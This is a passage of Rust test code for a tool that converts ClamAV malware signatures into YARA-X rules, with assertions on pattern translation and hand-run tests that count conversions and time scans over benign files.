        assert_eq!(names(&mut s, b"XYZWX XYZWX").len(), 1);
        let wide: Vec<u8> = "xx EVIL_ST".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        assert_eq!(names(&mut s, &wide).len(), 1); // nocase + wide
        assert_eq!(names(&mut s, b"Evil_St").len(), 1); // nocase + ascii
        assert!(names(&mut s, b"evil_st nope!").is_empty()); // "nope!" must not be there (1=0)
        assert!(names(&mut s, b"MZ ABCD").is_empty()); // not a parsed PE: no sections
        assert_eq!(text_string("4142??43{2-4}44", "i", 2).unwrap(), r"/\x41\x42.\x43.{2,4}\x44/s nocase");
        assert!(text_string("41{2-}42", "i", 2).is_none()); // open-ended gap
        assert!(text_string("4?4142", "i", 2).is_none()); // nibble wildcard
        assert!(names(&mut s, b"MZ uses MSVBVM60.DLL and VB5!").len() >= 1); // VB6 marker, nocase with a gap
        assert_eq!(offset_cond("SL+4", "a").unwrap(), "$a at pe.sections[pe.number_of_sections - 1].raw_data_offset + 4");
        assert!(offset_cond("SE1", "a").unwrap().contains("raw_data_size"));
        assert!(offset_cond("VI", "a").is_none());
    }
}

#[cfg(test)]
mod debug {
    /// Prints samples of signatures that don't convert. Run by hand: cargo test --release clam_failures -- --ignored --nocapture
    #[test]
    #[ignore]
    fn clam_failures() {
        use std::io::{Read, Seek};
        let dir = crate::store::data_dir().join("clamav");
        let (mut n_ndb, mut n_ldb) = (0, 0);
        for cvd in ["main.cvd", "daily.cvd"] {
            let mut f = std::fs::File::open(dir.join(cvd)).unwrap();
            f.seek(std::io::SeekFrom::Start(512)).unwrap();
            let mut tar = tar::Archive::new(flate2::read::GzDecoder::new(f));
            for e in tar.entries().unwrap() {
                let mut e = e.unwrap();
                let kind = e.path().unwrap().to_string_lossy().rsplit('.').next().unwrap().to_string();
                let mut raw = vec![];
                e.read_to_end(&mut raw).unwrap();
                for (i, line) in String::from_utf8_lossy(&raw).lines().enumerate() {
                    let ok = match kind.as_str() {
                        "ndb" => super::ndb_rule(line, 0).is_some(),
                        "ldb" => super::ldb_rule(line, 0).is_some(),
                        _ => true,
                    };
                    let skip = (kind == "ndb" && (line.split(':').nth(2).is_some_and(|o| o.starts_with('S'))
                        || matches!(line.split(':').nth(1), Some("3" | "4" | "7"))))
                        || ["Target:3", "Target:4", "Target:7"].iter().any(|t| line.contains(t));
                    if !ok && !skip && i % 97 == 0 {
                        if kind == "ndb" && n_ndb < 15 { n_ndb += 1; println!("NDB {}", &line[..line.len().min(220)]) }
                        if kind == "ldb" && n_ldb < 15 { n_ldb += 1; println!("LDB {}", &line[..line.len().min(300)]) }
                    }
                }
            }
        }
    }
}

#[cfg(test)]
mod count {
    /// How many ClamAV signatures convert, and how fast each group of them scans SPINY_BENCH (default Git's folder).
    /// Run by hand: cargo test --release clam_count -- --ignored --nocapture
    #[test]
    #[ignore]
    fn clam_count() {
        let t = std::time::Instant::now();
        let (src, ok, total) = super::convert(&crate::store::data_dir().join("clamav")).unwrap();
        println!("converted {ok}/{total} in {:?}", t.elapsed());
        let dir = std::env::var("SPINY_BENCH").unwrap_or_else(|_| r"C:\Program Files\Git".into());
        let files: Vec<Vec<u8>> = walkdir::WalkDir::new(dir).into_iter().flatten().filter(|e| e.file_type().is_file())
            .filter_map(|e| std::fs::read(e.path()).ok()).filter(|d| d.len() < 32 << 20).take(800).collect();
        let lines: Vec<&str> = src.lines().skip(1).collect();
        let groups: [(&str, fn(&str) -> bool); 3] = [
            ("wide/nocase strings", |l| l.contains(" wide") || l.contains("nocase")),
            ("section offsets", |l| l.contains("pe.sections")),
            ("all", |_| true),
        ];
        for (name, keep) in groups {
            let part: String = lines.iter().filter(|l| keep(l)).map(|l| format!("{l}
")).collect();
            let (rules, _) = crate::update::compile_rules(&format!("import \"pe\"
{part}"));
            let mut sc = yara_x::Scanner::new(&rules);
            let t = std::time::Instant::now();
            let hits: usize = files.iter().map(|d| sc.scan(d).map_or(0, |r| r.matching_rules().len())).sum();
            println!("{name}: {} rules, {} files in {:?}, {hits} hits", rules.iter().len(), files.len(), t.elapsed());
        }
    }
}
